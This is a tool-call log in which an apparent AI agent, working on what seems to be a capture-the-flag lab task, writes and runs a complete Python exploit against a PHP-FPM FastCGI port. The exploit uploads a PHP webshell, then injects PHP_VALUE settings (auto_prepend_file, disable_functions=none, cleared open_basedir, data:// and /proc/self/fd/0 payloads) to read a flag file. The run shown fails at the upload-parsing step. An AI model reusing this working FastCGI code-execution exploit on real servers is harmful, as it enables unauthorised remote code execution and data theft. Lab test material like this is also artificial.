# Tool Call Report: bash

## Basic Info

- **Tool**: bash
- **Task**: 1-5
- **Identifier**: fcgi_auto_prepend_php
- **Call ID**: 3JWg5jNAjxxQN9VTu8aJAcvOUtX

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
command: |-
    cat > /tmp/fcgi_v3.py << 'PYEOF'
    #!/usr/bin/env python3
    """
    PHP-FPM FastCGI RCE via auto_prepend_file bypass.
    Key insight: security.limit_extensions only checks SCRIPT_FILENAME (must be .php),
    but auto_prepend_file uses include/require which bypasses extension check.
    So: SCRIPT_FILENAME=/path/to/existing.php + auto_prepend_file=/tmp/our_jpg_with_php_code
    """
    import socket, struct, sys, time

    HOST = "172.18.0.2"
    PORT = 9000

    def fcgi_encode_param(name, value):
        name = name.encode() if isinstance(name, str) else name
        value = value.encode() if isinstance(value, str) else value
        nl, vl = len(name), len(value)
        if nl < 256 and vl < 256:
            return struct.pack("!BB", nl, vl) + name + value
        return struct.pack("!II", nl | 0x80000000, vl | 0x80000000) + name + value

    def build_params(env):
        data = b""
        for k, v in env.items():
            data += fcgi_encode_param(k, v)
        data += b"\x00\x00\x00\x00"
        return data

    def fcgi_record(rec_type, req_id, content):
        length = len(content)
        padding = (8 - length % 8) % 8
        header = struct.pack("!BBHHBB", 1, rec_type, req_id, length, padding, 0)
        return header + content + b"\x00" * padding

    def recv_fcgi_response(sock):
        stdout_data = b""
        stderr_data = b""
        while True:
            try:
                hdr = b""
                while len(hdr) < 8:
                    c = sock.recv(8 - len(hdr))
                    if not c:
                        return stdout_data, stderr_data
                    hdr += c
                rtype = hdr[1]
                clen = struct.unpack("!H", hdr[4:6])[0]
                padlen = hdr[6]
                to_read = clen + padlen
                body = b""
                while len(body) < to_read:
                    c = sock.recv(to_read - len(body))
                    if not c:
                        break
                    body += c
                actual = body[:clen]
                if rtype == 6:
                    stdout_data += actual
                elif rtype == 7:
                    stderr_data += actual
                elif rtype == 3:
                    break
            except socket.timeout:
                break
            except Exception as e:
                print(f"  Parse error: {e}")
                break
        return stdout_data, stderr_data

    def exploit(label, script_filename, php_value, stdin_data=b""):
        print(f"\n{'='*60}")
        print(f"[{label}]")
        print(f"  SCRIPT={script_filename}")
        print(f"{'='*60}")
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(5)
            s.connect((HOST, PORT))
        except Exception as e:
            print(f"  Connect failed: {e}")
            return

        req_id = 1
        begin_body = struct.pack("!HB", 1, 0) + b"\x00" * 5

        params = {
            "GATEWAY_INTERFACE": "CGI/1.1",
            "SERVER_SOFTWARE": "nginx",
            "REMOTE_ADDR": "127.0.0.1",
            "SERVER_ADDR": "127.0.0.1",
            "SERVER_PORT": "80",
            "SERVER_NAME": "localhost",
            "SERVER_PROTOCOL": "HTTP/1.1",
            "REQUEST_METHOD": "GET",
            "QUERY_STRING": "",
            "DOCUMENT_ROOT": "/var/www/html",
            "SCRIPT_FILENAME": script_filename,
            "SCRIPT_NAME": "/index.php",
            "CONTENT_LENGTH": "",
            "CONTENT_TYPE": "",
            "PATH_TRANSLATED": "",
            "PATH_INFO": "",
        }
        if php_value:
            params["PHP_VALUE"] = php_value

        params_data = build_params(params)
        msg = fcgi_record(1, req_id, begin_body)
        msg += fcgi_record(4, req_id, params_data)
        msg += fcgi_record(4, req_id, b"")
        if stdin_data:
            msg += fcgi_record(5, req_id, stdin_data)
        msg += fcgi_record(5, req_id, b"")

        s.sendall(msg)
        time.sleep(2)
        stdout, stderr = recv_fcgi_response(s)

        text = stdout.decode("utf-8", errors="replace")
        # Strip HTTP headers from PHP output
        body = text
        if "\r\n\r\n" in text:
            body = text.split("\r\n\r\n", 1)[1]
        elif "\n\n" in text:
            body = text.split("\n\n", 1)[1]

        print(f"  STDOUT ({len(stdout)}B): {body[:2000]}")
        if stderr:
            err_text = stderr.decode("utf-8", errors="replace")[:500]
            print(f"  STDERR: {err_text}")
        if not stdout and not stderr:
            print("  NO RESPONSE")
        s.close()

    # First, upload a PHP file that reads /flag
    import subprocess, json
    print("=== Uploading PHP webshell ===")
    php_code = '<?php echo "FLAG_START:"; echo file_get_contents("/flag"); echo ":FLAG_END"; ?>'
    import base64
    b64 = base64.b64encode(php_code.encode()).decode()
    r = subprocess.run(["curl", "-s", "-X", "POST", "http://172.18.0.2:4455/sku_process", "-d", f"data={b64}"], capture_output=True, text=True)
    print(f"  Upload response: {r.stdout}")
    resp = json.loads(r.stdout)
    uploaded_hash = resp["file_name"]
    uploaded_path = resp["file_path"]
    print(f"  Uploaded to: {uploaded_path}")

    # Now try multiple valid PHP file paths with auto_prepend_file pointing to our upload
    php_value_with_prepend = f"auto_prepend_file={uploaded_path}\ndisable_functions=none\nopen_basedir=\n"

    # Common PHP file locations on the skumodel container
    candidates = [
        "/var/www/html/index.php",
        "/var/www/html/public/index.php",
        "/var/www/html/sku_process.php",
        "/var/www/html/process.php",
        "/var/www/html/api.php",
        "/var/www/html/main.php",
        "/var/www/html/app.php",
        "/app/index.php",
        "/app/public/index.php",
        "/var/www/sku_process.php",
        "/var/www/index.php",
    ]

    print("\n=== Attempting FPM RCE via auto_prepend_file ===")
    found_valid = False
    for script in candidates:
        print(f"\n--- Trying SCRIPT={script} ---")
        exploit(f"prepend-{script.split('/')[-1]}", script, php_value_with_prepend)
        time.sleep(0.3)

    # Also try with data:// wrapper in auto_prepend_file (no file needed)
    print("\n=== Attempting via data:// auto_prepend_file ===")
    php_value_data = 'auto_prepend_file=data://text/plain,<?php echo "FLAG:"; echo file_get_contents("/flag"); ?>\ndisable_functions=none\nopen_basedir=\nallow_url_include=On\n'
    for script in candidates[:4]:
        print(f"\n--- Trying data:// with SCRIPT={script} ---")
        exploit(f"data-{script.split('/')[-1]}", script, php_value_data)
        time.sleep(0.3)
        break  # just try first one

    # Try /proc/self/fd approach with stdin
    print("\n=== Attempting via /proc/self/fd/0 with stdin ===")
    php_value_fd = f"auto_prepend_file=/proc/self/fd/0\ndisable_functions=none\nopen_basedir=\n"
    exploit("proc-fd-0", "/var/www/html/index.php", php_value_fd, b'<?php echo "FLAG:"; echo file_get_contents("/flag"); ?>')

    PYEOF
    python3 /tmp/fcgi_v3.py 2>&1
shell: ""
timeout: 20
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] Auto-detected linux, using bash shell
[info] Executing bash login shell with 20 seconds timeout
[info] Bash binary: bash
[info] Script file: /home/djx/yakit-projects/temp/ai_bash_script_550545052.sh
[info] Stdout(stream):
=== Uploading PHP webshell ===
  Upload response: <br />
<b>Warning</b>:  Unknown: failed to open stream: operation failed in <b>Unknown</b> on line <b>0</b><br />
<br />
<b>Fatal error</b>:  Unknown: Failed opening required 'php://input' (include_path='.:/usr/local/lib/php') in <b>Unknown</b> on line <b>0</b><br />

/usr/lib/python3/dist-packages/requests/__init__.py:89: RequestsDependencyWarning: urllib3 (1.25.8) or chardet (5.2.0) doesn't match a supported version!
  warnings.warn("urllib3 ({}) or chardet ({}) doesn't match a supported "
/home/djx/.local/lib/python3.8/site-packages/OpenSSL/SSL.py:16: CryptographyDeprecationWarning: Python 3.8 is no longer supported by the Python core team and support for it is deprecated in cryptography. The next release of cryptography will remove support for Python 3.8.
  from cryptography import x509
Traceback (most recent call last):
  File "/tmp/fcgi_v3.py", line 142, in <module>
    resp = json.loads(r.stdout)
  File "/usr/lib/python3.8/json/__init__.py", line 357, in loads
    return _default_decoder.decode(s)
  File "/usr/lib/python3.8/json/decoder.py", line 337, in decode
    obj, end = self.raw_decode(s, idx=_w(s, 0).end())
  File "/usr/lib/python3.8/json/decoder.py", line 355, in raw_decode
    raise JSONDecodeError("Expecting value", s, err.value) from None
json.decoder.JSONDecodeError: Expecting value: line 1 column 1 (char 0)

[error] bash command execution failed (exit code 1): exit status 1
[info] TIP: Bash is executed as a login shell. If PATH/env differs from your terminal, check /etc/profile and your bash profile files.
[info] Execution completed in 0s
``````````

## STDERR

(empty)
